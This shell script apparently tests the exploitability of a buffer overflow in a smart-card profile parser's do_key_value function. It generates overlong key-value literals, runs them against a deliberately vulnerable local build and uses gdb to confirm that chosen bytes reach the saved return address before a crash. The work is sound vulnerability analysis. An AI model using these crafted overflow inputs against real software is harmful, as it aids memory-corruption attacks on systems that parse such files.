#!/bin/sh
# W406: measure whether the literal overflow in do_key_value reaches any
# saved control datum before the second memcpy faults. Requires build-real.sh
# first (plain real-parser build in work/). No network, no card, loopback only.
set -eu
cd "$(dirname "$0")/.."
mkdir -p evidence
count=0

gen_literal () {
  python3 - "$1" "$2" <<'PY'
import sys
length, out = int(sys.argv[1]), sys.argv[2]
value = "=" + "".join(chr(ord("A") + (i % 26)) for i in range(length))
open(out, "w", encoding="ascii").write(
    'cardinfo {\n    key CHV1 {\n        value = "' + value + '";\n    }\n}\n')
PY
}

text () { grep -q "$2" "evidence/w406-$1.out" || { echo "FAIL $1 missing $2"; exit 1; }; }
rc_is () { [ "$(cat "evidence/w406-$1.rc")" = "$2" ] || { echo "FAIL $1 rc"; exit 1; }; }
run_plain () {
  name=$1; profile=$2
  set +e
  PROFILE_SKIP_FREE=1 work/profile-vuln-plain "$profile" > "evidence/w406-$name.out" 2>&1
  rc=$?
  set -e
  printf '%d\n' "$rc" > "evidence/w406-$name.rc"
  printf '%s rc=%d\n' "$name" "$rc"
  count=$((count + 1))
}

# 8 bytes past key[32] at the heap sink corrupt the top chunk; a later
# malloc aborts. Longer literals segfault: no longer length reaches the
# epilogue, so the overwritten return slot is never consumed.
gen_literal 40 evidence/w406-literal40.profile
run_plain literal40 evidence/w406-literal40.profile
rc_is literal40 134
text literal40 'malloc(): corrupted top size'

for n in 48 200; do
  gen_literal "$n" "evidence/w406-literal$n.profile"
  run_plain "literal$n" "evidence/w406-literal$n.profile"
  rc_is "literal$n" 139
done

# A 96-byte literal writes chosen bytes to keybuf+88, the saved RIP slot,
# but the same overflow overwrites key_len at keybuf+40. The reloaded length
# makes the second memcpy fault before the epilogue is reached.
gen_literal 96 evidence/w406-literal96.profile
run_plain literal96 evidence/w406-literal96.profile
rc_is literal96 139

gdb -q -batch \
  -ex 'set pagination off' \
  -ex 'break do_key_value' \
  -ex 'run evidence/w406-literal96.profile' \
  -ex 'break profile.c:999' \
  -ex 'continue' \
  -ex 'printf "SAVED_RIP_AT_SINK=%p\n", *(void**)($rbp+8)' \
  -ex 'continue' \
  -ex 'bt 3' \
  --args work/profile-vuln-plain evidence/w406-literal96.profile \
  > evidence/w406-gdb.out 2>&1
count=$((count + 1))
text gdb 'SAVED_RIP_AT_SINK=0x5251504f4e4d4c4b'
text gdb '__memcpy_avx_unaligned_erms ()'

printf 'W406_OK %d/0\n' "$count"
